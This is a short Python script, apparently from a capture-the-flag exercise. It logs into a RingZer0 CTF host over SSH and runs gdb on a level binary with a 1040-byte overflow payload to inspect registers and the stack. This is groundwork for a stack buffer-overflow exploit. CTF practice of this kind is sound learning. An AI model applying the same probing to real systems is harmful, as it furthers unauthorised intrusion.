#!/usr/bin/env python3
import paramiko, shlex
payload='A'*1040
cmd="gdb -q /levels/level1 -ex 'set pagination off' -ex 'break *0x804843b' -ex 'run %s' -ex 'info registers esp ebp eax' -ex 'x/4wx $esp' -ex 'quit' 2>&1 | head -80" % payload
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('challenges.ringzer0ctf.com', port=10080, username='level1', password='level1', timeout=12)
stdin, stdout, stderr=c.exec_command(cmd, timeout=20)
print(stdout.read().decode('latin-1','replace'))
print(stderr.read().decode('latin-1','replace'))
c.close()
